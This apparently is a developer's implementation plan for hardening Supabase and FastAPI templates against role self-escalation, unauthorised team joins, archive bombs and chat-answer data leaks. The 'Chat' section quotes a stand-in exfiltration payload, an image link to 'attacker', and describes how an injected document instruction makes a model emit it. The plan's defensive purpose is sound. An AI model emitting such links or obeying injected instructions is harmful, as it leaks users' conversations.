# Plan: addon-security-majors   (entry: docs/specs/addon-security-majors.md · research: docs/work/addon-security-majors/research.md · design: n/a)
Token profile: critical
Base: 451693e2d49e6c467088a0e5672bc5ff58954f53

## Pour toi (lecture 3 min)
Taille : moyenne · Migration destructive : aucune migration

### Objectif
Un projet qui recopie les modèles Supabase et FastAPI du kit n'hérite plus de quatre failles : se nommer admin, entrer dans une équipe sans invitation, saturer la mémoire du serveur avec un petit fichier, faire sortir des données par une réponse du chat.
Les exemples corrigés sont exécutés pour de vrai avant d'être livrés, pas seulement relus.

### Ce que ça touche
~~~
LoopKit/
├── addons/
│   ├── supabase/
│   │   ├── skills/patterns/rls.md                  (~) colonnes protégées, et qui écrit dans les équipes
│   │   ├── skills/templates/migration.md           (~) l'exemple n'utilise plus la colonne `role`
│   │   └── commands/database/migration.md          (~) une ligne : une colonne de droits se protège
│   └── fastapi/
│       ├── skills/patterns/rag-ingestion.md        (~) taille décompressée vérifiée, mémoire limitée
│       ├── skills/patterns/file-upload.md          (~) dit ce que le contrôle à l'envoi ne voit pas
│       ├── skills/patterns/rag-chat.md             (~) ni image ni lien actif dans une réponse
│       └── commands/backend/security.md            (~) deux contrôles de plus à l'audit
├── .claude/hooks/test-workflow-contracts.sh        (~) contrôles des quatre corrections
└── docs/work/
    ├── addon-security-majors/proof.md              (+) résultats des essais réels
    └── supabase-stack-minors/follow-ups.md         (~) les quatre points marqués faits
~~~
Légende : (+) nouveau · (~) modifié · (-) supprimé

### Tables
Aucune table dans ce dépôt. Dans les exemples : `users` (droits par colonne), `team_members` (lecture seule côté client), `team_invitations` (nouvelle, réservée au serveur).

### Pourquoi chaque ajout
- Table d'exemple `team_invitations` et sa fonction serveur : critère 3, il faut montrer par où passe un ajout de membre.
- Fichier d'exemple `archive_guard.py` : critère 4, la taille est vérifiée avant toute lecture.
- Affichage avec `react-markdown` dans l'exemple : critère 6. Rien n'est installé dans le kit ni dans tes projets.
- Alternative écartée : une table de rôles séparée (conseil de Supabase), une table et une jointure de plus.

### Comment tu testes
1. Lire `docs/work/addon-security-majors/proof.md` → chaque attaque y est refusée, chaque usage normal accepté.
2. Dans un projet Supabase qui suit le modèle, un utilisateur connecté modifie son propre `role` → refus `42501`.
3. Dans un projet FastAPI qui suit le modèle, envoyer un petit xlsx qui se décompresse à plus de 200 Mo → ce document passe en erreur, les autres continuent.

## Skips
- INTERFACE: SKIP — no screen.
- DB, backend, front of this repo: SKIP — kit texts and one suite. Migrations: none.

## Write chain (sequential)
1. Suite — ASM1 to ASM4 in `test-workflow-contracts.sh`, after the SR block, and the SM7 pin of the renamed example. Seen red before any text.
2. Supabase — `rls.md`, `templates/migration.md`, `commands/database/migration.md`. ASM1 and ASM2 green.
3. FastAPI ingestion — `rag-ingestion.md`, `file-upload.md`, the upload line of `/backend:security`. ASM3 green.
4. FastAPI chat — `rag-chat.md`, the rendering line of `/backend:security`. ASM4 green.
5. Proof — run the shown blocks (`## Verification by execution`), write `proof.md`; a failure changes the text and its case, then the proof runs again.
6. Records — mark the four lines in `docs/work/supabase-stack-minors/follow-ups.md`; then kit-lint, and the full kit set in the background from the review start (criterion 9).

## Parallel lots (inside this track, same tree)
Steps 2, 3 and 4 share the suite and `/backend:security`: written in sequence. In step 5 the Postgres, Python and React runs are independent and run at the same time, outside the repo.

## Track isolation
- Worktree: none, single track. Branch `feat/addon-security-majors` from main.
- Shared foundations touched: none.

## Files
| Path | Create/Edit | Role |
| --- | --- | --- |
| `addons/supabase/skills/patterns/rls.md` | Edit | two sections, two checklist lines, one row in "Things that are not authorization" |
| `addons/supabase/skills/templates/migration.md` | Edit | the example column is `locale`; one sentence on privilege columns |
| `addons/supabase/commands/database/migration.md` | Edit | one safety rule |
| `addons/fastapi/skills/patterns/rag-ingestion.md` | Edit | `archive_guard.py`, memory limit in `parse_pool.py`, tree and notes |
| `addons/fastapi/skills/patterns/file-upload.md` | Edit | what the magic bytes do not see, pointer to the guard |
| `addons/fastapi/skills/patterns/rag-chat.md` | Edit | the wrong sentence, "Rendering the answer" |
| `addons/fastapi/commands/backend/security.md` | Edit | one line under Input, one under LLM-specific |
| `.claude/hooks/test-workflow-contracts.sh` | Edit | ASM1 to ASM4, SM7 pin |
| `.claude/hooks/kit-audit-surface.py`, `.claude/hooks/test-audit-surface.sh` | Edit | added by review round 1 (SH1): the ship audit sees the chat rendering and the archive code |
| `docs/work/addon-security-majors/proof.md` | Create | what was run, results, stand-ins, what is not proved |
| `docs/work/supabase-stack-minors/follow-ups.md` | Edit | the four `major` lines marked done |

Permission widening: none

## Contracts

### Role (`rls.md`, new section "RLS filters rows, not columns", after "Policy shape")
Text: an "update own row" policy lets the user change every column their grant covers; a column REVOKE under a table-wide grant does nothing. Then:

```sql
-- INSERT too: a table-wide INSERT lets a client choose its own role.
REVOKE ALL ON public.users FROM anon, authenticated;
GRANT SELECT ON public.users TO authenticated;
GRANT UPDATE (full_name, avatar_url) ON public.users TO authenticated;
GRANT SELECT, INSERT, UPDATE, DELETE ON public.users TO service_role;
```

Notes: the block goes with RLS and the own-row SELECT and UPDATE policies, in the same migration: alone, it opens every profile to every signed-in user. It also closes DELETE for the user and any `anon` read of a public profile: grant those back on purpose if the product needs them. The profile row is created by the server or by a signup trigger, which never copies a privilege column from `raw_user_meta_data`: the caller fills it at sign-up, and the trigger does not run as `authenticated`. A column added later is closed until it is granted. Supabase itself advises a separate roles table when many columns or roles are involved. Same rule for `plan`, `credits`, `team_id`.

`templates/migration.md`: `locale TEXT`, default `'en'`, same three migrations; then "A privilege column (`role`, `plan`) also needs column grants: `patterns/rls.md`". No second `GRANT … TO authenticated` in that file (SB8).

### Membership (`rls.md`, new section "Who writes `team_members`", under "Multi-tenant / team access")
Rule: every policy above trusts this table, so a client that can write it chooses its teams. The client reads; the server writes.

```sql
CREATE TABLE IF NOT EXISTS public.team_members (
  team_id UUID NOT NULL REFERENCES public.teams(id) ON DELETE CASCADE,
  user_id UUID NOT NULL REFERENCES auth.users(id) ON DELETE CASCADE,
  role TEXT NOT NULL DEFAULT 'member',
  PRIMARY KEY (team_id, user_id)
);
ALTER TABLE public.team_members ENABLE ROW LEVEL SECURITY;
REVOKE ALL ON public.team_members FROM anon, authenticated;
GRANT SELECT ON public.team_members TO authenticated;
GRANT SELECT, INSERT, UPDATE, DELETE ON public.team_members TO service_role;
CREATE POLICY "team_members_select_own"
  ON public.team_members FOR SELECT
  TO authenticated
  USING ((select auth.uid()) = user_id);

-- Server only: RLS on, no policy, nothing for the client.
CREATE TABLE IF NOT EXISTS public.team_invitations (
  id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
  team_id UUID NOT NULL REFERENCES public.teams(id) ON DELETE CASCADE,
  email TEXT NOT NULL,                 -- lowercased
  token_hash TEXT NOT NULL UNIQUE,     -- never the token itself
  expires_at TIMESTAMPTZ NOT NULL,
  accepted_at TIMESTAMPTZ
);
ALTER TABLE public.team_invitations ENABLE ROW LEVEL SECURITY;
REVOKE ALL ON public.team_invitations FROM anon, authenticated;
GRANT SELECT, INSERT, UPDATE, DELETE ON public.team_invitations TO service_role;

CREATE OR REPLACE FUNCTION public.accept_team_invitation(p_token_hash TEXT, p_user_id UUID, p_email TEXT)
RETURNS UUID
LANGUAGE plpgsql
SECURITY INVOKER
SET search_path = ''
AS $$
DECLARE v_team UUID;
BEGIN
  UPDATE public.team_invitations SET accepted_at = now()
  WHERE token_hash = p_token_hash AND email = lower(p_email)
    AND accepted_at IS NULL AND expires_at > now()
  RETURNING team_id INTO v_team;
  IF v_team IS NULL THEN RETURN NULL; END IF;    -- unknown, used, expired, or another address
  INSERT INTO public.team_members (team_id, user_id) VALUES (v_team, p_user_id)
  ON CONFLICT DO NOTHING;                         -- an existing member keeps their role
  RETURN v_team;
END;
$$;
REVOKE EXECUTE ON FUNCTION public.accept_team_invitation(TEXT, UUID, TEXT) FROM PUBLIC, anon, authenticated;
GRANT EXECUTE ON FUNCTION public.accept_team_invitation(TEXT, UUID, TEXT) TO service_role;
```

Text beside it: the edge function authenticates the user (`patterns/edge-function-auth.md`), takes the id and the email from the verified user, never from the body, refuses when `user.email_confirmed_at` is empty (never read `user_metadata`, the user can edit it), then calls the function. Creating an invitation, changing a role or removing a member goes the same way, after the server has read that the caller is an admin of **that** team: `service_role` bypasses RLS, so this check is the only one. The primary key also serves `is_team_member`. On a table that already exists the CREATE does nothing: check that `(team_id, user_id)` is unique there, or add it in its own migration, before relying on `ON CONFLICT`; the REVOKE and the grants apply either way.
"Things that are not authorization": a row "`auth.uid() = user_id` on INSERT into a membership table: it proves who joins, not that they were invited".
Checklist: "Privilege columns: no table-wide INSERT or UPDATE for `authenticated`, granted column by column" and "Membership tables: read-only for the client, written by the server after its own check".
`commands/database/migration.md`: one bullet, same two rules, pointing at `rls.md`.

### Ingestion (`rag-ingestion.md`)
New block, run in the worker, so its own memory and time are bounded too:

```python
# app/services/ingestion/archive_guard.py
from pathlib import Path
from zipfile import ZipFile

ARCHIVE_SUFFIXES = {".docx", ".xlsx"}
MAX_EXPANDED_BYTES = 200 * 1024 * 1024
MAX_ENTRIES = 10_000


class ArchiveTooLargeError(Exception):
    """The document expands past what a worker may read."""


def assert_archive_size(path: Path) -> None:
    """Read the declared sizes only: nothing is expanded."""
    if path.suffix.lower() not in ARCHIVE_SUFFIXES:
        return
    with ZipFile(path) as archive:
        entries = archive.infolist()
    if len(entries) > MAX_ENTRIES or sum(e.file_size for e in entries) > MAX_EXPANDED_BYTES:
        raise ArchiveTooLargeError("Archive expands past the limit")
```

`read_pages` calls `assert_archive_size(path)` before `extract(path)`.
`parse_pool.py`: `WORKER_MEMORY_BYTES = 2 * 1024**3`, `initializer=_limit_memory` on the executor (`max_workers=1,` kept):

```python
def _limit_memory() -> None:
    """Runs in the worker. Linux only: elsewhere the container's limit is the guard."""
    if sys.platform != "linux":
        logger.warning("Parse worker started without a memory limit on %s", sys.platform)
        return
    import resource

    _, hard = resource.getrlimit(resource.RLIMIT_AS)
    limit = WORKER_MEMORY_BYTES if hard == resource.RLIM_INFINITY else min(WORKER_MEMORY_BYTES, hard)
    resource.setrlimit(resource.RLIMIT_AS, (limit, hard))
```

In `run_in_parse_pool`, any failure kills the worker, whatever its type (`except TimeoutError` stays as it is; the two clauses after it become one `except BaseException`; the bullet "A crash or a timeout kills only its own" says "any failure"): a C library that ran out of memory raises its own error, so the type does not tell whether the process is still sound. A refused document costs one process start.
Notes: two guards, two roles. The declared size is written by the sender: the check stops an honest bomb cheaply, not a lying one. `zipfile` cuts what it returns to the declared size, but expands up to 1 GiB per read before that, and accepts the member if its CRC was forged. The memory limit is what bounds a lying archive, a PDF, or XML that costs far more in memory than on disk. The limit counts address space, not used memory: measure your parsers' imports before lowering it, and give the host `POOL_WORKERS` times that value. Open xlsx with `read_only=True`; `openpyxl` needs `defusedxml` against entity expansion. Not applied on Windows; not verified on macOS, where the code does not set it. `error_message` may hold `ArchiveTooLargeError`, `MemoryError`, `BrokenProcessPool` or a library's own type: the UI has a sentence for the first and a default one for the rest.
`file-upload.md`: the magic bytes only say "this is a zip"; the expanded size is checked in the parse worker, `patterns/rag-ingestion.md`.
`/backend:security`, Input: "Archive formats (docx, xlsx): expanded size capped before parsing, parse worker memory-limited".

### Chat (`rag-chat.md`)
The sentence becomes: a model that can only emit text can still leak: an instruction hidden in a document makes it write `![](https://attacker/?d=<conversation>)`, and a page that renders Markdown sends the data by loading the image, with no click.
New section "Rendering the answer":

```tsx
// src/features/chat/components/AnswerMarkdown.tsx
import type { ReactElement } from 'react'
import Markdown from 'react-markdown'

/** Model output: no image is loaded, a link stays plain text. */
export function AnswerMarkdown({ text }: { text: string }): ReactElement {
  return (
    <Markdown disallowedElements={['img', 'a']} unwrapDisallowed>
      {text}
    </Markdown>
  )
}
```

Notes: never add `rehype-raw` here; another renderer follows the same rule, whatever its name; citations come from the `sources` frame, built by the server, never from the model's text; `Content-Security-Policy: img-src 'self' data:` is the second barrier, useless behind a same-origin image proxy that takes any URL.
`/backend:security`, LLM-specific: "Model output rendered as Markdown or HTML: no remote image, no active link, no raw HTML".

## Test plan (gate — validated by the user before EXECUTE)

### Test-first
none: no `utils`, `mapper`, `repository` or `services` file, no `app/services` module in this repo.

### Suite cases — `.claude/hooks/test-workflow-contracts.sh`
**Reproduction** (each fails on the current texts)
- [ ] ASM1 no migration example adds a privilege column to `public.users`, and `rls.md` holds `REVOKE ALL ON public.users FROM anon, authenticated` before the column GRANT, in that order
- [ ] ASM2 `rls.md` holds, for `team_members` and for `team_invitations`, `ENABLE ROW LEVEL SECURITY` and `REVOKE ALL … FROM anon, authenticated`; `authenticated` gets SELECT alone on the first and nothing on the second; no Supabase text shows a client write policy or grant on them; the invitation function has its REVOKE EXECUTE and is granted to `service_role` alone
- [ ] ASM3 the guard compares both limits and raises, in that order; `read_pages` calls it before `extract`; `_limit_memory` calls `resource.setrlimit` and the executor takes it as `initializer=`; a failure of any type kills the worker
- [ ] ASM4 the sentence "can only be talked into saying something wrong" is gone, the shown component disallows `img` and `a`, and `/backend:security` holds the rendering line (the TSX block starts with `// <path>`: `fa_block` does not find it, the case extracts it itself)

**Business rules**
- [ ] ASM1b `rls.md` says a column REVOKE under a table-wide grant does nothing, and no Supabase text shows one as a fix
- [ ] ASM2b both checklist lines and the "Things that are not authorization" row are present
- [ ] ASM1c `rls.md` says a signup trigger never copies a privilege column from `raw_user_meta_data`, and names `email_confirmed_at` for the invitation
- [ ] ASM3b `file-upload.md` points to the guard, `/backend:security` holds the archive line, the notes name Windows and macOS and say that the memory limit is what stops a lying archive
- [ ] ASM4b no FastAPI or Next.js text shows `rehype-raw` in use for a model's answer

**Added by review round 1** (`route-review-1.json`)
- [ ] ASM1 a grant on all tables, a bare or listed table name and a privilege column added in a list are seen; the text says a new column is readable at once (D2, T2)
- [ ] ASM2 the membership block creates the index of its own-row policy; removing a member deletes their pending invitations (D1, F2)
- [ ] ASM3 the shown Python runs on stubs: archive refused, worker limit, text cap; the notes name the API process and the new error (F1, T1)
- [ ] ASM3b (round 2, S1) the parse slots are not credited with bounding the API process; the cap is per document; the missing limit on ingestions is said, named and used for host sizing
- [ ] A101 to A105 in `test-audit-surface.sh`: a Markdown renderer, the archive guard or the parse pool arms `input-output`; an ordinary component and an unrelated service do not (SH1)

**Amended pin**
- [ ] SM7 default first: same order, on `ADD COLUMN locale TEXT;` and `SET DEFAULT 'en';`

**Mutation check, by hand, not kept** (criterion 8), each line removed and seen red under its own case: the `users` REVOKE and the column GRANT (ASM1); the REVOKE ALL, the ENABLE ROW LEVEL SECURITY and the REVOKE EXECUTE (ASM2); the size comparison, its `raise`, the guard call, `setrlimit`, `initializer=`, the kill on any failure (ASM3); `disallowedElements` and the audit line (ASM4).

### Verification by execution (blocks extracted verbatim, outside the repo)
Postgres — official Supabase image 17.6.1.158 in a throwaway container of our own, on a free port, removed after; `prescripto-postgres` never touched:
- [ ] before: with a table-wide UPDATE grant and the "update own" policy, a signed-in user makes themselves admin (the defect, seen)
- [ ] after: UPDATE of own `role` → 42501; UPDATE of `full_name` → 1 row; INSERT with `role = 'admin'` → 42501; upsert of `role` → 42501
- [ ] `REVOKE UPDATE (role)` alone, under the table-wide grant → still succeeds (the trap, seen)
- [ ] a signed-in user: INSERT, UPDATE and DELETE on `team_members` → 42501; SELECT returns their own rows only; `team_invitations` and `accept_team_invitation` → 42501
- [ ] `service_role`: a valid invitation adds the member; used twice, expired, unknown, or for another email → NULL and no row; two calls at the same time → one member

Python 3.12, real `openpyxl` and `python-docx`:
- [ ] an ordinary xlsx and docx pass and are read
- [ ] a small xlsx declaring more than 200 MB → `ArchiveTooLargeError`, the worker's peak memory staying flat
- [ ] more than 10,000 entries → `ArchiveTooLargeError`
- [ ] a docx that understates its size, read through python-docx in the shown pool, with a wrong CRC then with a matching one: the worker's peak memory is recorded and stays under the limit, that document fails or comes out truncated, the next one is read
- [ ] a parse that passes the memory limit → that call fails, its worker is killed, a parse running beside it finishes, and the next call works; once with a Python allocation, once inside PyMuPDF, its error type recorded
- [ ] PyMuPDF, openpyxl and python-docx import and run under the 2 GiB limit

React — `react-markdown` rendered to HTML:
- [ ] inline image, reference image, raw `<img>`, link and autolink → no `img` and no `a` element in the result, the link's text kept (raw HTML comes out as escaped text)
- [ ] ordinary Markdown (headings, lists, code) unchanged

### Existing cases that must stay green
SB8, SM7 (other needles), SR15 (the `## Authorization` section does not move), FA9, FA10, RP5, RP6, and every `sb_absent` and `fa_absent` scan.

## Vigilance (carried from research)
- A column REVOKE is never shown as a fix under a table-wide grant.
- INSERT and upsert are closed as well as UPDATE; `team_members` is closed for UPDATE and DELETE too.
- A server function that writes membership says who checks the caller: `service_role` bypasses RLS.
- Each text says what its guard covers: declared size on one side, memory on the other.
- The worker still starts where the limit is not supported, and says so in the log.
- A PDF is not an archive, and a lying archive is not seen by the size check: only the memory limit covers them.
- A signup trigger that copies `role` from `raw_user_meta_data` undoes the column grants: the text must say so.
- A C library out of memory raises its own error type: the worker is killed on any failure.
- The `users` block stands on its own on a new table: SELECT for `authenticated`, all verbs for `service_role`.
- `CREATE TABLE IF NOT EXISTS` does nothing on an existing `team_members`: the text says what to check.
- The confirmed email comes from `user.email_confirmed_at`, never from `user_metadata`.
- The React proof looks for elements, not for the characters `src=`.
- "No image" holds for reference images and raw HTML.
- No suite pin is replaced by a weaker one; the SR15 hash does not move.
- `docs/measurements/post-quantum-2026-12-26.md` is another subject: never staged.
- The uncommitted closing lines of `arbiter-lean-context` (board, audit) go with this pass's commit.

## Acceptance criteria (carried from the entry artifact)
- [ ] 1. No shown migration example adds a privilege column to a table its users can update; the text says RLS does not filter columns and shows grants that let a user update their profile fields and not their role.
- [ ] 2. The shown grants, run on a real Postgres, refuse a signed-in user's UPDATE of their own `role` and accept an UPDATE of an allowed column; if no Postgres can be used, the PR says so.
- [ ] 3. `rls.md` says who writes `team_members`, shows no client INSERT, UPDATE or DELETE path to it, and its checklist holds the rule; the shown SQL, run the same way, refuses a signed-in user who inserts themselves into a team.
- [ ] 4. The shown ingestion code refuses a small archive whose expanded size passes the cap, without expanding it, and accepts an ordinary xlsx and docx; both are run, not only read.
- [ ] 5. The parse worker's memory limit is shown and seen to stop a parse that passes it, only that document failing; the platforms where it does not apply are named.
- [ ] 6. `rag-chat.md` no longer says that a text-only model can only be wrong; it names the image leak and gives the rule "no remote image", for the renderer the kit's front stack uses, and says what happens to links.
- [ ] 7. `/backend:security` has a check for the chat rendering rule.
- [ ] 8. A kit suite fails when any of the four corrections is removed.
- [ ] 9. All kit suites and kit-lint are green.

## Decisions taken before the plan (user, 2026-12-28)
- Role: column grants, not a separate roles table.
- Links in a chat answer: plain text.
- Contract sentence on the lying archive: amended once on the user's word to "never expands past the size it declares", on a wrong conclusion of mine. Measured since: a 1.5 MB file declaring 1,000 bytes took the process to 1,042 MB. Proposed at the gate: "on Linux, an archive that lies about its size cannot exhaust the server: what it really expands to is bounded by the worker's memory limit." The plan is written for that sentence.

## Plan critic
- completeness: 95
- quality: 93
- surviving blockers: none
- pass 1: two Majors (F1 confirmed by a run, F2 literal), closed by the rewrite; pass 2: clear, five Minors taken into the texts.

## Gate
- 2026-12-28 go (user)
- Contract: amended: the lying-archive sentence now reads "on Linux, … bounded by the worker's memory limit" (user's choice at this gate; the plan was already written for it)
- Role: column grants, or a separate roles table? → column grants
- An archive that lies about its size: which guard stops it? → the memory limit, measured
- Links in a chat answer? → plain text
